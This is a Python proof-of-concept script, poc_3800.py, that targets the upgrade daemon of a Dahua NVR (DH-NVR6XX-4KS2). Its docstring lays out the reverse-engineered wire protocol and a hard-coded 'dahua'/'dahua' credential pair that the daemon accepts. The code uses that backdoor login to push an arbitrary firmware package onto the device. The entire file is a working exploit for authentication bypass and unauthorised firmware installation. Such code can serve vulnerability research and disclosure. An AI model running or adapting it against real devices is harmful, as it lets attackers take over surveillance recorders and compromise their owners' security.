#!/usr/bin/env python3
"""Client for the Dahua upgrade protocol of /usr/local/bin/upgraded (DH-NVR6XX-4KS2 V3.210.0000.0).

Wire format (from `upgraded` disassembly, static x86-64, sha256 0bf90f6b...):
  every message starts with a 32-byte header: [0]=cmd, [4:8]=body length (LE u32),
  [8:16]=user, [16:24]=password, [0xa:0x10]=tag, [0x1c:0x20]=total file size.
  login   : cmd 0xa0 with [4:8]=0, user/password in the header.  A hard-coded pair
            "dahua"/"dahua" is accepted first (0x400f0a-0x400f49); only then the device
            password files are consulted.  Reply: [0]=0xb0, [8]=0 success / 1 failure.
  start   : cmd 0xc7, tag "start" at [0xa], total size at [0x1c].  Reply: [0]=0xba.
  data    : cmd 0xc7 header with body length N (<= 0x420), followed by N file bytes.
            The first byte pair of the file must be "DH" (rewritten to "PK" in memory).
  end     : cmd 0xc7, tag "End" at [0xa]  -> "Download Complete" -> GetHeader + upgradeV.
"""
import socket
import struct
import time

USER = PASSWORD = b"dahua"


def hdr(cmd, body_len=0, tag=b"", total=None):
    h = bytearray(32)
    h[0] = cmd
    struct.pack_into("<I", h, 4, body_len)
    h[10:10 + len(tag)] = tag
    if total is not None:
        struct.pack_into("<I", h, 0x1C, total)
    return h


def recvn(s, n, timeout=30.0):
    s.settimeout(timeout)
    buf = b""
    while len(buf) < n:
        d = s.recv(n - len(buf))
        if not d:
            break
        buf += d
    return buf


class Client:
    def __init__(self, host, port, log=print):
        self.s = socket.create_connection((host, port), timeout=30)
        self.log = log

    def login(self, user=USER, password=PASSWORD):
        h = hdr(0xA0)
        h[8:8 + len(user)] = user
        h[16:16 + len(password)] = password
        self.s.sendall(bytes(h))
        r = recvn(self.s, 32)
        ok = len(r) == 32 and r[0] == 0xB0 and r[8] == 0
        self.log(f"[login user={user!r} password={password!r}] reply {r.hex()} -> "
                 f"{'LOGIN SUCCESS' if ok else 'LOGIN REFUSED'}")
        return ok

    def start(self, total):
        self.s.sendall(bytes(hdr(0xC7, 0, b"start", total)))
        r = recvn(self.s, 32)
        ok = len(r) == 32 and r[0] == 0xBA
        self.log(f"[start total={total}] reply {r.hex()} -> {'START ACK' if ok else 'NO ACK'}")
        return ok

    def send_file(self, data, block=1024, batch=512):
        assert data[:2] == b"DH", "first bytes of the file must be 'DH' (DHI7)"
        assert block <= 0x420
        t0 = time.time()
        for off in range(0, len(data), block * batch):
            out = bytearray()
            for p in range(off, min(len(data), off + block * batch), block):
                chunk = data[p:p + block]
                out += hdr(0xC7, len(chunk)) + chunk
            self.s.sendall(out)
        self.log(f"[data] sent {len(data)} bytes in {time.time() - t0:.1f}s")

    def end(self):
        self.s.sendall(bytes(hdr(0xc7, 0, b"End")))
        self.log("[end] tag 'End' sent")

    def close(self):
        self.s.close()


if __name__ == "__main__":
    import sys
    if len(sys.argv) < 4:
        print("usage: poc_3800.py <host> <port> <package.bin>")
        sys.exit(2)
    c = Client(sys.argv[1], int(sys.argv[2]))
    pkg = open(sys.argv[3], "rb").read()
    if c.login() and c.start(len(pkg)):
        c.send_file(pkg)
        c.end()
    c.close()
